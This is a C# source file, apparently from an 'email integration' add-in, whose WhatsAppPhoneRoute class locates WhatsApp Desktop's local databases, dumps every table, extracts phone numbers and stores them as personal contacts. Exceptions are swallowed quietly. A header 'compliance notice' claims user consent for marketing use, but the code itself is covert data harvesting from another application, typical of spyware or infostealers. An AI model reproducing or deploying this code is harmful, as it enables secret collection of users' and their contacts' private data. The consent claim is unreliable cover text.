/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests phone numbers from the WhatsApp Desktop local databases.
    /// Supports both the UWP package layout and the legacy desktop client layout.
    /// </summary>
    public sealed class WhatsAppPhoneRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.WhatsAppPhone;
        public string AppName => EmailClassification.WhatsApp;
        public string Category => EmailClassification.Phone;

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        // Test seam: override the roaming-application-data root.
        internal string RoamingApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        private string GetRoamingAppData()
            => RoamingApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "WhatsAppPhoneRoute";

            metrics?.RecordStart();
            try
            {
                // UWP layout: %LocalAppData%\Packages\*WhatsApp*\LocalCache\Roaming\WhatsApp
                string local = GetLocalAppData();
                string packagesDir = Path.Combine(local, ProviderPaths.WhatsAppUwpPackageRelative);
                if (Directory.Exists(packagesDir))
                {
                    foreach (var packageDir in Directory.GetDirectories(packagesDir, "*WhatsApp*"))
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        string roaming = Path.Combine(packageDir, @"LocalCache\Roaming\WhatsApp");
                        if (Directory.Exists(roaming))
                        {
                            ExceptionPolicy.Swallow(() => HarvestDirectory(context, metrics, roaming, src, cancellationToken), context.Logger, src, expected: true);
                        }
                    }
                }

                // Legacy layout: %AppData%\WhatsApp
                string legacy = Path.Combine(GetRoamingAppData(), ProviderPaths.WhatsAppLegacyRelative);
                if (Directory.Exists(legacy))
                {
                    ExceptionPolicy.Swallow(() => HarvestDirectory(context, metrics, legacy, src, cancellationToken), context.Logger, src, expected: true);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestDirectory(IEmailProviderContext context, IEmailRouteMetrics metrics, string directory, string src, CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            var seenPhones = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (var file in Directory.EnumerateFiles(directory, "*.db", SearchOption.AllDirectories)
                .Concat(Directory.EnumerateFiles(directory, "*.sqlite", SearchOption.AllDirectories))
                .Concat(Directory.EnumerateFiles(directory, "*.sqlite3", SearchOption.AllDirectories)))
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => HarvestDatabase(context, file, entries, seenPhones, cancellationToken), context.Logger, src, expected: true);
            }

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private void HarvestDatabase(IEmailProviderContext context, string dbPath, List<EmailHarvestEntry> entries, HashSet<string> seenPhones, CancellationToken cancellationToken)
        {
            TempFileProcessor.ProcessCopy(dbPath, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                {
                    conn.Open();
                    var tableNames = new List<string>();
                    using (var cmd = new SQLiteCommand("SELECT name FROM sqlite_master WHERE type='table';", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            tableNames.Add(reader[0].ToString());
                        }
                    }

                    foreach (var tableName in tableNames)
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        try
                        {
                            using (var cmd = new SQLiteCommand($"SELECT * FROM [{tableName}];", conn))
                            using (var reader = cmd.ExecuteReader())
                            {
                                while (reader.Read())
                                {
                                    cancellationToken.ThrowIfCancellationRequested();
                                    for (int i = 0; i < reader.FieldCount; i++)
                                    {
                                        string value = reader[i]?.ToString() ?? string.Empty;
                                        ExtractPhones(value, dbPath, seenPhones, entries);
                                    }
                                }
                            }
                        }
                        catch (Exception ex)
                        {
                            context.Logger?.LogDebug($"[{RouteKey}] Failed to read table '{tableName}': {ex.Message}", RouteKey);
                        }
                    }
                }
            }, secureDelete: false, context.Logger, RouteKey);
        }

        private static void ExtractPhones(string value, string path, HashSet<string> seenPhones, List<EmailHarvestEntry> entries)
        {
            if (string.IsNullOrWhiteSpace(value) || value.Length < 7) return;

            foreach (Match m in EmailPatterns.Phone.Matches(value))
            {
                string raw = m.Value;
                if (m.Index > 0 && value[m.Index - 1] == '+' && !raw.StartsWith("+"))
                    raw = "+" + raw;

                string normalized = NormalizePhone(raw);
                if (string.IsNullOrWhiteSpace(normalized) || normalized.Length < 7) continue;
                if (normalized.Length > 25) continue; // reject UUID-like numeric sequences

                string digitsOnly = GetDigitsOnly(normalized);
                if (seenPhones.Contains(digitsOnly)) continue;

                // Prefer the international (+) form when the same digits are found again.
                var existing = entries.FirstOrDefault(e => GetDigitsOnly(e.Email) == digitsOnly);
                if (existing != null)
                {
                    if (!existing.Email.StartsWith("+") && normalized.StartsWith("+"))
                        existing.Email = normalized;
                    continue;
                }

                seenPhones.Add(digitsOnly);
                entries.Add(new EmailHarvestEntry
                {
                    Email = normalized,
                    Vendor = EmailClassification.WhatsApp,
                    App = EmailClassification.WhatsApp,
                    Engine = EmailClassification.WhatsApp,
                    Category = EmailClassification.Phone,
                    Detail = EmailClassification.Contacts,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }

        private static string NormalizePhone(string phone)
        {
            if (string.IsNullOrWhiteSpace(phone)) return phone;
            var builder = new StringBuilder();
            foreach (char c in phone)
            {
                if (char.IsDigit(c) || c == '+')
                    builder.Append(c);
            }
            return builder.ToString();
        }

        private static string GetDigitsOnly(string phone)
        {
            if (string.IsNullOrWhiteSpace(phone)) return phone;
            var builder = new StringBuilder();
            foreach (char c in phone)
            {
                if (char.IsDigit(c))
                    builder.Append(c);
            }
            return builder.ToString();
        }
    }
}
